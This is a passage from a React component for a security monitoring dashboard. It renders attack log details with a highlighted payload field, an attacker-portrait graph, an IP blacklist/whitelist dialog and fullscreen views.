                                                                                {selectedLog.intelTypes?.[0]}攻击可能导致系统安全风险，建议立即进行安全加固和漏洞修复。攻击者可能利用此漏洞获取敏感信息或控制系统权限。
                                                                            </Typography.Text>
                                                                        </div>
                                                                        <div style={{ display: 'flex', gap: '8px' }}>
                                                                            <Typography.Text strong style={{ width: '80px', flexShrink: 0 }}>Payload：</Typography.Text>
                                                                            <div style={{ flex: 1, background: '#fafafa', padding: '12px', borderRadius: '4px' }}>
                                                                                <Typography.Text code style={{ wordBreak: 'break-all', whiteSpace: 'pre-wrap' }}>
                                                                                    {(() => {
                                                                                        const payload = selectedLog.requestInfo?.body?.payload || 'Base64编码的攻击载荷...';
                                                                                        const highlight = selectedLog.requestInfo?.body?.highlight;
                                                                                        if (!highlight) return payload;
                                                                                        const parts = payload.split(highlight);
                                                                                        if (parts.length === 1) return payload;
                                                                                        return (
                                                                                            <>
                                                                                                {parts[0]}
                                                                                                <span style={{ backgroundColor: '#fff566', color: '#000', padding: '0 2px' }}>
                                                                                                    {highlight}
                                                                                                </span>
                                                                                                {parts[1]}
                                                                                            </>
                                                                                        );
                                                                                    })()}
                                                                                </Typography.Text>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </Card>
                                                        )}
                                                    </Space>
                                                </div>
                                            ),
                                            rowExpandable: () => true,
                                        }}
                                        scroll={{ x: 'max-content' }}
                                        pagination={false}
                                    />
                                ),
                            },
                            ...(detailSourceTab === 'intelligence' ? [{
                                key: 'attackerPortrait',
                                label: '攻击者画像',
                                children: (() => {
                                    const { attackNodes, attackEdges } = getAttackPortraitData();
                                    return (
                                        <>
                                            <div style={{ borderRadius: '6px' }}>
                                                <style dangerouslySetInnerHTML={{ __html: attackPortraitStyles }} />
                                                <div style={{
                                                    width: '100%',
                                                    height: portraitExpandedSubNodes.size > 0 ? '900px' : (portraitExpandedNodes.size > 0 ? '750px' : '550px'),
                                                    transition: 'height 0.3s ease'
                                                }} className="attack-portrait-flow">
                                                    <ReactFlow
                                                        nodes={attackNodes}
                                                        edges={attackEdges}
                                                        nodeTypes={nodeTypes}
                                                        onNodeClick={(_event, node) => {
                                                            if (['target', 'method', 'industry', 'port'].includes(node.id)) {
                                                                handlePortraitNodeClick(node.id);
                                                            } else if (node.id.startsWith('method-') && !node.id.includes('-1-')) {
                                                                handlePortraitSubNodeClick(node.id);
                                                            }
                                                        }}
                                                        fitView
                                                        fitViewOptions={{ padding: 0.2 }}
                                                        zoomOnScroll={false}
                                                        nodesDraggable={false}
                                                        nodesConnectable={false}
                                                    >
                                                        <Controls showZoom={true} showFitView={true} showInteractive={false}>
                                                            <ControlButton onClick={() => setFullscreenModal({ open: true, type: 'portrait' })}>
                                                                <FullscreenOutlined />
                                                            </ControlButton>
                                                        </Controls>
                                                        <Background />
                                                    </ReactFlow>
                                                </div>
                                            </div>
                                        </>
                                    );
                                })(),
                            }] : []),
                        ]}
                    />
                )}
            </Drawer>

            <Modal
                title={`添加到${listType === 'black' ? '黑' : '白'}名单`}
                open={timeModalVisible}
                onOk={handleConfirmAddToList}
                onCancel={() => setTimeModalVisible(false)}
                okText="确认"
                cancelText="取消"
                centered
                style={{ top: '20px' }}
            >
                <Space direction="vertical" style={{ width: '100%' }} size="large">
                    <div>
                        <Typography.Text>IP地址：{selectedLog?.attackIp}</Typography.Text>
                    </div>
                    <Space direction="vertical" size="middle" style={{ width: '100%' }}>
                        <div style={{ display: 'flex', alignItems: 'center', gap: '8px' }}>
                            <InputNumber
                                min={0}
                                value={duration}
                                onChange={(value) => setDuration(value || 0)}
                                style={{ flex: 1 }}
                                disabled={timeUnit === 'forever'}
                            />
                            <Radio.Group
                                value={timeUnit}
                                onChange={(e) => handleTimeUnitChange(e.target.value)}
                                optionType="button"
                                buttonStyle="solid"
                                options={timeUnits.map(unit => ({
                                    label: unit.label,
                                    value: unit.value
                                }))}
                            />
                        </div>
                    </Space>
                </Space>
            </Modal>

            {/* 全屏Modal */}
            <Modal
                title={
                    <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between' }}>
                        <Typography.Title level={4} style={{ margin: 0, fontSize: '18px' }}>
                            {fullscreenModal.type === 'portrait' ? '攻击者画像' : '关联分析'}
                        </Typography.Title>
                        <Button
                            type="text"
                            icon={<FullscreenExitOutlined />}
                            onClick={() => setFullscreenModal({ open: false, type: null })}
                        >
                            退出全屏
                        </Button>
                    </div>
                }
                open={fullscreenModal.open}
                onCancel={() => setFullscreenModal({ open: false, type: null })}
                closable={false}
                footer={null}
                width="95vw"
                centered
                styles={{
                    body: {
                        height: '85vh',
                        padding: '20px',
                    }
                }}
            >
                {fullscreenModal.type === 'portrait' && (() => {
                    const { attackNodes, attackEdges } = getAttackPortraitData();
                    return (
                        <div style={{ height: '100%', width: '100%' }}>
                            <style dangerouslySetInnerHTML={{ __html: attackPortraitStyles }} />
                            <div style={{ height: '100%', width: '100%' }} className="attack-portrait-flow">
                                <ReactFlow
                                    nodes={attackNodes}
                                    edges={attackEdges}
                                    nodeTypes={nodeTypes}
                                    onNodeClick={(_event, node) => {
                                        if (['target', 'method', 'industry', 'port'].includes(node.id)) {
                                            handlePortraitNodeClick(node.id);
                                        } else if (node.id.startsWith('method-') && !node.id.includes('-1-')) {
                                            handlePortraitSubNodeClick(node.id);
                                        }
                                    }}
                                    fitView
                                    fitViewOptions={{ padding: 0.2 }}
                                    zoomOnScroll={true}
                                    nodesDraggable={true}
                                    nodesConnectable={false}
                                >
                                    <Controls showZoom={true} showFitView={true} showInteractive={false} />
                                    <Background />
                                </ReactFlow>
                            </div>
                        </div>
                    );
                })()}
                {fullscreenModal.type === 'evidence' && (() => {
                    const { nodes, edges } = getFlowData();
                    return (
                        <div style={{ height: '100%', width: '100%' }}>
                            <style dangerouslySetInnerHTML={{ __html: attackPortraitStyles }} />
                            <div style={{ height: '100%', width: '100%' }} className="attack-portrait-flow">
                                <ReactFlow
                                    nodes={nodes}
                                    edges={edges}
                                    nodeTypes={nodeTypes}
                                    fitView
                                    fitViewOptions={{ padding: 0.2 }}
                                    zoomOnScroll={true}
                                    nodesDraggable={true}
                                    nodesConnectable={false}
                                    defaultEdgeOptions={{
                                        type: 'smoothstep',
                                        animated: true,
                                        style: {
                                            stroke: '#b1b1b7',
                                            strokeWidth: 1,
                                            strokeDasharray: '5 5',
                                        },
                                        markerEnd: { type: MarkerType.ArrowClosed, color: '#b1b1b7' },
                                    }}
                                >
                                    <Background />
                                    <Controls showZoom={true} showFitView={true} showInteractive={false} />
                                </ReactFlow>
                            </div>
                        </div>
                    );
                })()}
            </Modal>
        </div>
    );
};

export default AttackLogs;
